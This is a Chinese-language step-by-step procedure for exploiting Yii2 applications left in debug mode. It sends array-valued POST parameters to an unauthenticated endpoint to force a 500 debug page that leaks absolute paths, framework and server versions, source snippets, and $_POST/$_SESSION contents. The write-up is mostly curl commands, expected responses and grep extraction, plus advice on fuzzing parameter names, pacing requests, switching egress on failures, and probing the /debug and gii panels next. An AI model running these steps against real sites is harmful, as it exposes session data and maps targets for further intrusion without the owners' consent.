# Yii2 生产环境调试模式开启 → 500 异常页信息泄露（可复现流程）

## 适用面
- Yii2（advanced 或 basic 模板）Web 应用，YII_DEBUG 未关闭（或 YII_ENV 仍为 dev / 生产未替换 errorHandler）。
- 有任意 `application/x-www-form-urlencoded` 的 POST 业务接口。
- 无需认证；请求只读，不会写业务数据。

## 1. 指纹与基线
```bash
T=https://TARGET
P=/index/common/publish

curl -sS -k --http1.1 -i -X POST "$T$P" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'control=load-index-public&language=auto'
# 200 + Content-Type: application/json;charset=utf-8
# {"status":true,"data":{"article_id":112,"title":"..."}}
# 说明该接口真实存活，且 control/language 是被业务读取的标量参数
```

## 2. 触发调试异常页
```bash
curl -sS -k --http1.1 -D dbg.hdr -o dbg.html -X POST "$T$P" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'control[]=load-config&language[]=auto'
```
期望：
```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=UTF-8
Content-Length: 74222        # 70~80KB 量级
```
页面头部：
```html
<title>yii\base\ErrorException</title>
...
yii\base\ErrorException: Array to string conversion
  in /www/wwwroot/<APP>/vendor/yiisoft/yii2/i18n/MessageSource.php:104
```
堆栈帧（示意，路径随部署不同）：
```
#0 ... yii\base\ErrorHandler->handleError()
#4 /www/wwwroot/<APP>/frontend/controllers/index/CommonController.php(93): yii\BaseYii::t()
#6 /www/wwwroot/<APP>/vendor/yiisoft/yii2/base/InlineAction.php(60): call_user_func_array()
...
#N /www/wwwroot/<APP>/frontend/web/index.php(...)
Yii Framework 2.0.55   nginx/1.30.4
```
页面尾部回显本次请求的 `$_POST` 与 `$_SESSION`。

## 3. 判据（必须都有）
| # | 判据 |
|---|---|
| 1 | HTTP 500 且 `Content-Type: text/html`（不是 JSON 兜底、不是 nginx 默认 502/504） |
| 2 | 正文含 `yii\base\ErrorException` 与 `Array to string conversion`（典型落点 `i18n/MessageSource.php:104`） |
| 3 | Stack trace 中出现应用绝对路径与源码定位（`frontend/controllers/...:行号`、`frontend/web/index.php`），且渲染 `$_POST`/`$_SESSION` |

```bash
grep -E '<title>yii\\base\\ErrorException|Array to string conversion|_POST|_SESSION|Yii Framework' dbg.html
grep -oE '/[A-Za-z0-9_./-]+/(frontend|vendor|common)/[A-Za-z0-9_./-]+\.php' dbg.html | sort -u
```

## 4. 触发面泛化
- 与 `control` 的具体取值无关：凡控制流最终进入 `Yii::t()` / `BaseYii::t()` 或字符串拼接，且被传参是数组，即命中。
- 已验证的通用 payload：`control[]=zzz&language[]=zzz` → 同样 500、同一调试页（只是回显的 `$_POST` 不同）。
- 打法：从页面/前端 chunk 里收集接口的标量参数名（page、size、type、lang、language、keyword…），逐个改成 `名[]=x`，一次只改一个，间隔 ≥1s。

## 5. 泄露内容 / 价值边界
得到：
- 应用绝对路径（部署目录）、Yii 框架版本、nginx 版本；
- 控制器与入口脚本的源码片段（调试页会带出错行上下若干行）；
- 本次 `$_POST` 与 `$_SESSION`（有登录态时能读到会话里的业务字段）。

通常拿不到：
- 环境变量、DB 连接串、Redis 口令——Yii2 默认异常页不 dump `$_SERVER`/env（这与 ThinkPHP app_debug 页有本质区别，别指望从这里直接拿密钥）。

## 6. 失败模式对照
| 现象 | 结论 |
|---|---|
| 200 / 正常 JSON | 参数被强转/过滤，或该 action 未把参数送进 `t()`/拼接 → 换接口或换参数 |
| 500 但只有短错误页（"An internal server error occurred."） | `YII_DEBUG=false`，本路线判否 |
| 500 + HTML 但无堆栈 | 自研异常处理器接管渲染 |
| TLS unexpected eof / 空响应 | 出口或目标抖动（本例约 50% 概率），`--http1.1` + 重试/换出口，不能据此判否 |
| `$_SESSION` 为空 | 匿名会话本就为空，属正常 |

## 7. 延伸（本例未验证）
YII_DEBUG 开启时，Yii2 官方 debug 模块（`/debug`、`?r=debug`）与 gii 可能同时暴露，可单独探测；那类面板才可能带 DB 配置/日志，属另一条路线。